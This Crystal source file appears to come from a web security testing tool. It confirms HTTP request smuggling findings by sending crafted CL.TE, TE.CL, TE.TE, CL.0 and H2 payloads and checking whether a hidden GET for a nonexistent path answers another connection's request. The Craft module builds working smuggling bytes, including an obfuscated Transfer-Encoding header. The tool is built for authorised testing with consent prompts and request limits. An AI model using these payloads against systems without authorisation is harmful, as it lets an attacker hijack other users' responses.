require "json"
require "./cache_status"
require "./plural"
require "./fuzz/engine"
require "./probe/active/request_smuggling"
require "./probe/issue"
require "./probe/proof"
require "./proxy/codec/http1"
require "./repeater/conn_pool"
require "./store"
require "./url"

module Gori
  # Confirms a request smuggling finding, and says whom it reaches.
  #
  # Probe's timing lead shows that two servers read one request differently. It cannot show what
  # follows from that, and neither can an odd answer on the same connection: HTTP pipelining and
  # a back-end connection held per client look alike there. So this check asks on ANOTHER
  # connection, and compares with what the same requests get when nothing is hidden in them:
  #
  #   1. What `/` and a path that does not exist answer. The second is the marker.
  #   2. CONTROL_ROUNDS of a well-formed twin of the attack, each with FOLLOW_UPS `/` requests
  #      on connections of their own. All of them come before the first attack, because a prefix
  #      left in a pool could reach a later control and spoil it.
  #   3. Up to ATTACK_ROUNDS of the attack and its follow-ups. A follow-up that gets the marker
  #      was answered with the hidden request. One that names the hidden path proves it, and
  #      `NEEDED` rounds that only match the marker's status are taken for it.
  #   4. After a match by status only, RECHECK_ROUNDS more of the twin. A site that answers the
  #      marker now and then on its own shows up there.
  #   5. Only when nothing reached another connection: the attack and one follow-up on the same
  #      one, and then whether pipelining explains that.
  #
  # The hidden request is a GET for a path that does not exist, and never does more. Even so, in
  # a shared pool another client can get its 404 before our follow-up collects it. That cannot be
  # ruled out, which is why every surface asks before it sends and the check stops at the
  # second hit.
  #
  # Each follow-up has a query of its own, so a cache in front stores the wrong answer under a key
  # nobody else asks for. When a cache ignores that query, nothing is attacked.
  module SmugglingConfirm
    FOLLOW_UPS     = 3
    CONTROL_ROUNDS = 3
    ATTACK_ROUNDS  = 4
    RECHECK_ROUNDS = 4
    NEEDED         = 2
    # The bound every surface states before it sends: 4 to learn the answers, the rounds, and then
    # either the recheck or 4 pairs on one connection, which are fewer.
    MAX_REQUESTS = 4 + (CONTROL_ROUNDS + ATTACK_ROUNDS + RECHECK_ROUNDS) * (1 + FOLLOW_UPS)

    # Attacks that may go unanswered in a row before the check gives up on more.
    MAX_UNANSWERED = 3

    TIMEOUT     = 5.seconds
    CANARY_MARK = "gori-smuggle-"

    enum Technique
      ClTe
      TeCl
      TeTe
      Cl0
      H2Cl
      H2Te

      # The technique a Probe finding names, nil for every other finding. The two `Expect`
      # leads (0.CL) are left out: turning one into a hit takes an early-response gadget that
      # differs per server.
      def self.for_code?(code : String) : Technique?
        case code
        when "request_smuggling_clte" then ClTe
        when "request_smuggling_tecl" then TeCl
        when "request_smuggling_tete" then TeTe
        when "request_smuggling_cl0"  then Cl0
        when "request_smuggling_h2cl" then H2Cl
        when "request_smuggling_h2te" then H2Te
        end
      end

      def label : String
        case self
        in ClTe then "CL.TE"
        in TeCl then "TE.CL"
        in TeTe then "TE.TE"
        in Cl0  then "CL.0"
        in H2Cl then "H2.CL"
        in H2Te then "H2.TE"
        end
      end

      # Whether both framings are in the request, so a server that reads the other one can
      # explain a hit on one connection as pipelining. HTTP/2 has no pipelining, and CL.0 has one
      # framing only.
      def pipelining_possible? : Bool
        cl_te? || te_cl? || te_te?
      end
    end

    enum Verdict
      # A request on another connection got the hidden request's answer.
      Confirmed
      # Only the next request on the same connection did.
      ConnectionOnly
      # The server on the socket reads the hidden request as an ordinary second request.
      Pipelining
      NotReproduced
      Inconclusive

      def token : String
        to_s.underscore
      end

      def title : String
        case self
        in Confirmed      then "CONFIRMED"
        in ConnectionOnly then "YOUR CONNECTION ONLY"
        in Pipelining     then "PIPELINING"
        in NotReproduced  then "NOT REPRODUCED"
        in Inconclusive   then "INCONCLUSIVE"
        end
      end

      # The severity it settles the finding at. nil leaves the finding alone: not seeing the
      # flaw is no evidence that it is absent.
      def severity : Store::Severity?
        case self
        in Confirmed                   then Store::Severity::Critical
        in ConnectionOnly              then Store::Severity::Medium
        in Pipelining                  then Store::Severity::Info
        in NotReproduced, Inconclusive then nil
        end
      end
    end

    # Where to send, taken from the flow the finding was built from.
    record Target, technique : Technique, scheme : String, host : String, port : Int32,
      transport : {Bool, Bool}, path : String = "/" do
      # nil when the flow does not ride the transport the technique is about, which happens when
      # the finding's own flow is gone and another stands in for it.
      def self.from(technique : Technique, detail : Store::FlowDetail, path : String = "/") : Target?
        transport = Probe::Active.transport(detail)
        return nil unless (transport[0] || transport[1]) == (technique.h2_cl? || technique.h2_te?)
        row = detail.row
        new(technique, row.scheme, row.host, row.port, transport, path)
      end

      def field_framed? : Bool
        transport[0] || transport[1]
      end

      def origin : Fuzz::Origin
        Fuzz::Origin.new(scheme, host, port)
      end

      def authority : String
        Url.authority(scheme, host, port)
      end

      def url : String
        "#{scheme}://#{authority}#{path}"
      end
    end

    NO_ANSWER = "no answer"

    # What a set of follow-ups answered: `404` ×2, `200` ×4.
    class Tally
      getter counts = {} of String => Int32

      def add(result : Repeater::Result) : Nil
        status = SmugglingConfirm.clean_status(result)
        key = status ? status.to_s : NO_ANSWER
        @counts[key] = (@counts[key]? || 0) + 1
      end

      def total : Int32
        @counts.values.sum
      end

      def to_s(io : IO) : Nil
        @counts.join(io, " · ") { |(key, n), text| text << key << " ×" << n }
      end
    end

    # One side of the comparison: the follow-ups of the harmless twin and of the attack.
    class Side
      getter normal = Tally.new
      getter after = Tally.new
      property attacks = 0
      property hits = 0
      # A hit named the hidden path, which nothing else could have put in the answer.
      property? proven = false

      def reached? : Bool
        proven? || hits >= NEEDED
      end
    end

    record Exchange, request : Bytes, result : Repeater::Result

    # What gave a hit away: the marker's status, or the hidden path itself in the answer.
    enum Hit
      None
      Status
      Echo
    end

    class Report
      getter target : Target
      property verdict : Verdict = Verdict::Inconclusive
      # Why nothing could be concluded, or what else is worth knowing.
      property note : String? = nil
      # Why gori itself refused a send (the request budget, the Sandbox, an exclude rule).
      property blocked_reason : String? = nil
      # What `/` and the missing path answer on their own.
      property home_status : Int32? = nil
      property marker_status : Int32? = nil
      getter other = Side.new
      getter same = Side.new
      # The answers the attack requests themselves got.
      getter attack_answers = Tally.new
      property sent = 0
      # The deciding pair: the attack, and the follow-up that got the hidden answer.
      property attack : Exchange? = nil
      property follow_up : Exchange? = nil

      def initialize(@target)
      end

      def summary : String
        case @verdict
        in .confirmed?
          "The smuggled request answered a request on another connection, so other users can be hit."
        in .connection_only?
          "Only the next request on the same connection was affected. Show what that is good for before you report it."
        in .pipelining?
          "The server reads the hidden request as an ordinary second request on your connection. This is HTTP pipelining, not a flaw."
        in .not_reproduced?
          "No request got the hidden request's answer. This does not prove that the server is safe."
        in .inconclusive?
          "The check could not decide."
        end
      end

      # One line of the comparison: who asked, and what they got before and after the attack.
      record Row, who : String, normal : String, after : String, hit : Bool = false

      # Empty when the check ended before its harmless rounds.
      def rows : Array(Row)
        return [] of Row if @other.normal.total == 0
        rows = [row("another connection", @other)]
        if @same.normal.total > 0
          rows << row("same connection", @same)
        elsif @verdict.confirmed?
          rows << Row.new("same connection", "not needed", "")
        end
        rows
      end

      private def row(who : String, side : Side) : Row
        Row.new(who, side.normal.to_s, side.attacks == 0 ? "not attacked" : side.after.to_s, side.hits > 0)
      end

      # The rows as aligned cells under their heading, a hit marked with `≠`.
      def self.table(rows : Array(Row)) : Array({String, String, String})
        return [] of {String, String, String} if rows.empty?
        width = {rows.max_of(&.normal.size), "NORMAL".size}.max + 3
        head = {" " * 21, "NORMAL".ljust(width), "AFTER ATTACK"}
        [head] + rows.map { |r| {r.who.ljust(21), r.normal.ljust(width), r.hit ? "#{r.after}  ≠" : r.after} }
      end

      # The whole result as text.
      def lines : Array(String)
        lines = ["#{@target.technique.label} · #{@verdict.title} · #{@target.url}", summary]
        @note.try { |note| lines << note }
        table = Report.table(rows)
        lines << "" unless table.empty?
        table.each { |cells| lines << cells.join.rstrip }
        lines << "" << "#{Gori.plural(@sent, "request")} sent."
      end

      # The finding's evidence once this verdict is saved. By its opening words the store knows that
      # a later timing lead must not raise the severity again.
      def evidence(flow_ids : Array(Int64) = [] of Int64) : String
        side, where = @verdict.confirmed? ? {@other, "another connection"} : {@same, "the same connection"}
        text = "#{Store.settled_evidence(@target.url)}#{where} got the hidden path's #{@marker_status}, not #{@home_status}, " \
               "after #{side.hits} of #{side.attacks} attacks"
        text += " (HTTP pipelining)" if @verdict.pipelining?
        text += "; flows #{flow_ids.map { |id| "##{id}" }.join(", ")}" unless flow_ids.empty?
        text
      end
    end

    # What every surface says before it sends, the first line being what will happen.
    def self.consent : {String, String}
      {"Sends up to #{MAX_REQUESTS} requests and stops at the second hit.",
       "If the flaw is real, another user may get a wrong page (a 404) in place of their own."}
    end

    # Where a finding is checked, or why it cannot be. `path` has to start with `/`: it goes on
    # the request line as it is.
    def self.target_for(store : Store, issue : Store::ProbeIssue, path : String = "/") : Target | String
      unless technique = Technique.for_code?(issue.code)
        return "0.CL (Expect) findings have no confirm check: a hit depends on a page that answers early, which differs per server" if issue.code.starts_with?("request_smuggling_expect")
        return "#{issue.code} is not a request smuggling finding"
      end
      unless path.starts_with?('/') && Proxy::Codec::Http1.request_token_safe?(path)
        return "path #{path.inspect} must start with / and hold no whitespace or control bytes"
      end
      flows = [issue.sample_flow_id, issue.proof_flow_id].compact.compact_map { |id| store.get_flow(id) }
      return "the flow this finding was built from is gone, so gori does not know where to send" if flows.empty?
      flows.each { |detail| Target.from(technique, detail, path).try { |t| return t } }
      "#{technique.label} needs #{technique.h2_cl? || technique.h2_te? ? "an HTTP/2" : "an HTTP/1.1"} flow, and this finding has none left"
    end

    # The two senders one check needs: a connection per request, and one connection kept open
    # (HTTP/2 only; over HTTP/1.1 `send_pipeline` is that). The caller closes `outbound`.
    def self.senders(target : Target, outbound : Outbound, verify_upstream : Bool,
                     overrides : HostOverrides?, timeout : Time::Span = TIMEOUT) : {Fuzz::Sender, Fuzz::Sender}
      http2, http3 = target.transport
      fresh, held = {false, true}.map do |keep|
        Fuzz::Sender.new(target.origin, outbound, http2, verify_upstream, timeout: timeout,
          keep_alive: keep, idle_conns: 1, overrides: overrides, http3: http3)
      end
      {fresh, held}
    end

    # Runs the check. nil when `stop` ended it, whatever it had seen by then.
    def self.check(target : Target, fresh : Fuzz::Backend, held : Fuzz::Backend, stop : Proc(Bool)? = nil) : Report?
      Run.new(target, fresh, held, stop).call
    end

    # The status of a complete answer, nil for anything else.
    def self.clean_status(result : Repeater::Result) : Int32?
      return nil if !result.ok? || result.incomplete? || result.head.empty?
      status = (result.response || Proxy::Codec::Http1.parse_response_head(result.head)).status
      status if status > 0
    rescue
      nil
    end

    # Files the deciding pair in History and settles the finding at the verdict's severity.
    # Returns the pair's flow ids, or nil when the verdict settles nothing or the project could not
    # be written.
    def self.save(store : Store, issue : Store::ProbeIssue, report : Report) : Array(Int64)?
      severity = report.verdict.severity || return nil
      attack = report.attack || return nil
      follow_up = report.follow_up || return nil
      return nil unless store.get_probe_issue(issue.id) # deleted while the check ran
      t = report.target
      pairs = [] of {Store::CapturedRequest, Store::CapturedResponse?}
      {attack, follow_up}.each do |ex|
        pairs << Probe::Proof.new(ex.request, ex.result, t.scheme, t.host, t.port, t.transport).pair(issue.code)
      end
      ids = store.insert_import_batch_ids(pairs)
      ids = [] of Int64 unless ids.size == pairs.size
      ids if store.settle_probe_issue(issue.id, severity, report.evidence(ids), ids.first?)
    end

    # The result as `gori run probe confirm --format json` and MCP `probe_confirm` print it.
    # `flows`: the filed pair, nil when nothing was saved.
    def self.report_json(j : JSON::Builder, issue_id : Int64, report : Report, flows : Array(Int64)?) : Nil
      j.object do
        j.field "id", issue_id
        j.field "technique", report.target.technique.label
        j.field "url", report.target.url.scrub
        j.field "verdict", report.verdict.token
        j.field "summary", report.summary
        report.note.try { |n| j.field "note", n.scrub }
        report.blocked_reason.try { |r| j.field "blocked_reason", r.scrub }
        j.field "sent", report.sent
        j.field "normal_status", report.home_status
        j.field "hidden_status", report.marker_status
        {"other_connection" => report.other, "same_connection" => report.same}.each do |name, side|
          next if side.normal.total == 0 && side.attacks == 0
          j.field name do
            j.object do
              j.field "attacks", side.attacks
              j.field "hits", side.hits
              j.field "normal", side.normal.counts
              j.field "after_attack", side.after.counts
            end
          end
        end
        j.field "saved", !flows.nil?
        flows.try { |ids| j.field "proof_flow_ids", ids }
        report.verdict.severity.try { |s| j.field "severity", s.label } if flows
      end
    end

    # The bytes, per technique. `hidden` is the path the smuggled GET asks for.
    module Craft
      extend self

      # The hidden request's last line stays open, so the next request's first line becomes the
      # rest of that header's value and exactly one request is answered.
      private def open_prefix(hidden : String) : String
        "GET #{hidden} HTTP/1.1\r\nX-Gori-Smuggle: 1"
      end

      def follow_up(t : Target, path : String) : Bytes
        "GET #{path} HTTP/1.1\r\nHost: #{t.authority}\r\n\r\n".to_slice
      end

      def attack(t : Target, hidden : String) : Bytes
        prefix = open_prefix(hidden)
        case t.technique
        in .cl_te? then both(t, "0\r\n\r\n#{prefix}")
        in .te_te? then both(t, "0\r\n\r\n#{prefix}", te: OBFUSCATED_TE)
        in .te_cl? then te_cl(t, hidden)
        in .cl0?   then post(t, "Content-Length: #{prefix.bytesize}\r\n", prefix)
        in .h2_cl? then post(t, "Content-Length: 0\r\n", prefix)
        in .h2_te? then post(t, CHUNKED_TE, "0\r\n\r\n#{prefix}")
        end
      end

      # The attack with nothing hidden in it: the same headers, which both readings end at the
      # same byte. Whatever the headers alone provoke, a block or a slow answer, shows up here.
      def twin(t : Target) : Bytes
        case t.technique
        in .cl_te?, .te_cl? then both(t, "0\r\n\r\n")
        in .te_te?          then both(t, "0\r\n\r\n", te: OBFUSCATED_TE)
        in .cl0?, .h2_cl?   then post(t, "Content-Length: 0\r\n", "")
        in .h2_te?          then post(t, CHUNKED_TE, "0\r\n\r\n")
        end
      end

      # The attack turned round: only a server that reads the socket the way the FRONT-END does
      # finds the hidden request here, and it finds a whole one.
      def mirror(t : Target, hidden : String) : Bytes
        inner = "GET #{hidden} HTTP/1.1\r\nHost: #{t.authority}\r\n\r\n"
        return both(t, "0\r\n\r\n#{inner}") if t.technique.te_cl?
        size = "#{inner.bytesize.to_s(16)}\r\n"
        both(t, "#{size}#{inner}\r\n0\r\n\r\n", te: te_header(t), length: size.bytesize)
      end

      CHUNKED_TE    = "Transfer-Encoding: chunked\r\n"
      OBFUSCATED_TE = "Transfer-Encoding : chunked\r\n"

      private def te_header(t : Target) : String
        t.technique.te_te? ? OBFUSCATED_TE : CHUNKED_TE
      end

      # The front-end reads the chunks, so the hidden request sits inside one and the `0`-chunk
      # follows it. Its own Content-Length takes that in, and then half of the next request:
      # half, because a front-end adds and drops headers, and a hidden request still short of its
      # body would leave the follow-up without an answer.
      private def te_cl(t : Target, hidden : String) : Bytes
        swallow = "\r\n0\r\n\r\n".bytesize + follow_up(t, "#{t.path}?gori-cb=00000000").size // 2
        inner = "GET #{hidden} HTTP/1.1\r\nHost: #{t.authority}\r\nContent-Length: #{swallow}\r\n\r\n"
        size = "#{inner.bytesize.to_s(16)}\r\n"
        both(t, "#{size}#{inner}\r\n0\r\n\r\n", length: size.bytesize)
      end

      private def both(t : Target, body : String, *, te : String = CHUNKED_TE,
                       length : Int32 = body.bytesize) : Bytes
        post(t, "Content-Length: #{length}\r\n#{te}", body)
      end

      private def post(t : Target, framing : String, body : String) : Bytes
        "POST #{t.path} HTTP/1.1\r\nHost: #{t.authority}\r\n#{framing}\r\n#{body}".to_slice
      end
    end

    # One check, start to verdict.
    private class Run
      # Raised to leave the check from any depth; `call` turns them into the return value.
      private class Stopped < Exception
      end

      private class Refused < Exception
      end

      # Attacks in a row that got no answer.
      @silent = 0

      def initialize(@target : Target, @fresh : Fuzz::Backend, @held : Fuzz::Backend, @stop : Proc(Bool)?)
        @report = Report.new(@target)
        @hidden = [] of String
        @echoes = false
      end

      def call : Report?
        if note = learn || control(CONTROL_ROUNDS)
          return conclude(:inconclusive, note)
        end
        if note = attack_others
          return conclude(:inconclusive, note)
        end
        return conclude(:confirmed) if @report.other.reached?
        same_connection
      rescue Stopped
        nil
      rescue ex : Refused
        @report.blocked_reason = ex.message
        conclude(:inconclusive, "gori stopped the check itself: #{ex.message}.")
      end

      private def conclude(verdict : Verdict, note : String? = nil) : Report
        @report.verdict = verdict
        @report.note = note
        @report
      end

      # ── sending ──────────────────────────────────────────────────────────────

      private def go_on! : Nil
        raise Stopped.new if @stop.try(&.call)
      end

      # Counts what went out. A send gori refused never did, and nothing after it can be compared.
      private def sent!(count : Int32) : Nil
        @report.sent += count
        return unless why = @fresh.blocked_reason || @held.blocked_reason
        @report.sent -= (@fresh.blocked + @held.blocked).to_i
        raise Refused.new(why)
      end

      private def send(backend : Fuzz::Backend, bytes : Bytes) : Repeater::Result
        go_on!
        backend.send(bytes, Fuzz::Backend.all_verbatim(bytes)).tap { sent!(1) }
      end

      private def follow_up_bytes : Bytes
        sep = @target.path.includes?('?') ? '&' : '?'
        Craft.follow_up(@target, "#{@target.path}#{sep}gori-cb=#{Random::Secure.hex(4)}")
      end

      private def new_path : String
        "/#{CANARY_MARK}#{Random::Secure.hex(6)}"
      end

      # A path to hide, remembered so an answer that names it is known.
      private def hidden_path : String
        new_path.tap { |path| @hidden << path }
      end

      # The follow-ups leave together: each takes a different back-end connection from a pool, and
      # the sooner they go, the less likely someone else meets the prefix first.
      private def follow_ups : Array(Exchange)
        go_on!
        done = Channel({Int32, Exchange}).new(FOLLOW_UPS)
        FOLLOW_UPS.times { |i| spawn_follow_up(i, done) }
        got = Array(Exchange?).new(FOLLOW_UPS, nil)
        FOLLOW_UPS.times { i, ex = done.receive; got[i] = ex }
        sent!(FOLLOW_UPS)
        got.compact
      end

      private def spawn_follow_up(i : Int32, done : Channel({Int32, Exchange})) : Nil
        bytes = follow_up_bytes
        spawn(name: "gori-smuggling-follow-up") do
          result = begin
            @fresh.send(bytes, Fuzz::Backend.all_verbatim(bytes))
          rescue ex
            Repeater::Result.new(Bytes.empty, nil, nil, 0_i64, ex.message || "send failed")
          end
          done.send({i, Exchange.new(result.wire || bytes, result)})
        end
      end

      # ── judging ──────────────────────────────────────────────────────────────

      # Each step answers why the check cannot go on, nil to go on.

      private def learn : String?
        homes = Array.new(2) { send(@fresh, follow_up_bytes) }
        @report.home_status = home = agreed(homes)
        return "The target gave no steady answer: #{trouble(homes)}." unless home
        if homes.any? { |r| CacheStatus.classify(r.head).hit? }
          return "A cache ignores the query, so a wrong answer could be stored for everyone. Nothing was attacked."
        end
        paths = Array.new(2) { new_path }
        missing = paths.map { |path| send(@fresh, Craft.follow_up(@target, path)) }
        @report.marker_status = marker = agreed(missing)
        return "A path that does not exist gave no steady answer: #{trouble(missing)}." unless marker
        @echoes = missing.zip(paths).all? { |r, path| mentions?(r, path) }
        return nil if home != marker || @echoes
        "#{@target.path} and a path that does not exist both answer #{home}, so a hit would not show. Try another path."
      end

      private def agreed(results : Array(Repeater::Result)) : Int32?
        statuses = results.map { |r| SmugglingConfirm.clean_status(r) }
        statuses.first if statuses.uniq.size == 1
      end

      private def trouble(results : Array(Repeater::Result)) : String
        results.each { |r| r.error.try { |e| return e } }
        return "no answer in time" if results.any?(&.timed_out?)
        results.join(", then ") { |r| SmugglingConfirm.clean_status(r).try(&.to_s) || "a cut-off answer" }
      end

      private def mentions?(result : Repeater::Result, path : String) : Bool
        needle = path.lchop('/')
        {result.head, result.body}.any? { |part| part && String.new(part).includes?(needle) }
      end

      # On a site whose missing page names the path asked for, a page that names none is the
      # site's own doing.
      private def hit(result : Repeater::Result) : Hit
        status = SmugglingConfirm.clean_status(result) || return Hit::None
        return Hit::Echo if @hidden.any? { |path| mentions?(result, path) }
        !@echoes && status == @report.marker_status ? Hit::Status : Hit::None
      end

      private def home?(result : Repeater::Result) : Bool
        SmugglingConfirm.clean_status(result) == @report.home_status
      end

      private def control(rounds : Int32) : String?
        rounds.times do
          send(@fresh, Craft.twin(@target))
          follow_ups.each do |ex|
            @report.other.normal.add(ex.result)
            next if hit(ex.result).none?
            return "A normal request got the missing path's #{@report.marker_status} with nothing hidden before it, so a hit proves nothing here."
          end
        end
        nil
      end

      private def attack_others : String?
        side = @report.other
        ATTACK_ROUNDS.times do
          attack = attack_once
          side.attacks += 1
          replies = follow_ups
          replies.each { |ex| side.after.add(ex.result) }
          hits = replies.map { |ex| hit(ex.result) }
          # One hidden request answers one follow-up. When all of them turn alike, it is the site.
          if hits.uniq.size == 1 && !hits[0].echo? && replies.none? { |ex| home?(ex.result) }
            return "The site stopped answering #{@report.home_status} to normal requests."
          end
          (hits.index(&.echo?) || hits.index(&.status?)).try { |at| keep(side, attack, replies[at], hits[at]) }
          break if side.reached? || @silent >= MAX_UNANSWERED
        end
        return nil if side.proven? || side.hits == 0
        side.reached? ? control(RECHECK_ROUNDS) : by_chance("Another connection", side)
      end

      private def attack_once : Exchange
        bytes = Craft.attack(@target, hidden_path)
        result = send(@fresh, bytes)
        @report.attack_answers.add(result)
        @silent = SmugglingConfirm.clean_status(result) ? 0 : @silent + 1
        Exchange.new(result.wire || bytes, result)
      end

      private def by_chance(who : String, side : Side) : String
        "#{who} got the missing path's #{@report.marker_status} once in #{Gori.plural(side.attacks, "attack")}, " \
        "which could be chance. Run the check again."
      end

      private def keep(side : Side, attack : Exchange, follow_up : Exchange, hit : Hit) : Nil
        side.hits += 1
        side.proven = true if hit.echo?
        @report.attack = attack
        @report.follow_up = follow_up
      end

      # No attack so far got an answer.
      private def unanswered? : Bool
        @report.attack_answers.counts.keys == [NO_ANSWER]
      end

      private def same_connection : Report
        return conclude(:not_reproduced, refusal) if unanswered?
        return conclude(:inconclusive, "The target stopped answering the attack.") if @silent >= MAX_UNANSWERED
        side = @report.same
        _, second, _ = exchange_pair(Craft.twin(@target))
        side.normal.add(second)
        unless hit(second).none?
          return conclude(:inconclusive, "A normal request on the same connection already got the missing path's answer.")
        end
        NEEDED.times do
          side.attacks += 1
          attack_pair(side)
          break if side.reached?
        end
        return conclude(:not_reproduced, refusal) if side.hits == 0
        return conclude(:inconclusive, by_chance("The next request on the same connection", side)) unless side.reached?
        return conclude(:connection_only) unless @target.technique.pipelining_possible?
        settle_pipelining
      end

      # The attack and a follow-up on one connection.
      private def attack_pair(side : Side) : Nil
        bytes = Craft.attack(@target, hidden_path)
        first, second, after = exchange_pair(bytes)
        side.after.add(second)
        return unless @target.field_framed? || Repeater::ConnPool.reusable_response?(first, "POST")
        found = hit(second)
        return if found.none?
        keep(side, Exchange.new(first.wire || bytes, first), Exchange.new(second.wire || after, second), found)
      end

      private def exchange_pair(bytes : Bytes) : {Repeater::Result, Repeater::Result, Bytes}
        after = follow_up_bytes
        return {send(@held, bytes), send(@held, after), after} if @target.field_framed?
        go_on!
        first, second = @fresh.send_pipeline([bytes, after])
        sent!(second.error == Repeater::Engine::PIPELINE_SKIPPED ? 1 : 2)
        {first, second, after}
      end

      # A hit on one connection has two readings. Either one server reads the socket the way the
      # attack needs, or a front-end reads it the other way and a server behind it does not. The
      # mirror tells which of the two holds the socket. One server takes the mirror as a whole and
      # then answers the follow-up as always. A front-end finds the request hidden there and
      # passes it on: that answer comes in place of the follow-up's, or none does, because the
      # server behind is still waiting for a body. A wait for the first answer alone would not
      # do, since a back-end may answer before the body is there.
      private def settle_pipelining : Report
        first, second, _ = exchange_pair(Craft.mirror(@target, hidden_path))
        return conclude(:connection_only) if first.timed_out? || second.timed_out? || !hit(second).none?
        return conclude(:pipelining) if home?(second)
        conclude(:inconclusive, "The next request on the same connection got the hidden request's answer, " \
                                "but HTTP pipelining could explain that as well.")
      end

      private def refusal : String?
        counts = @report.attack_answers.counts
        return "The target did not answer the attack at all." if unanswered?
        return nil unless counts.size == 1
        status = counts.first_key
        "The target refused every attack with #{status}." if status.starts_with?('4') && status != @report.home_status.to_s
      end
    end
  end
end
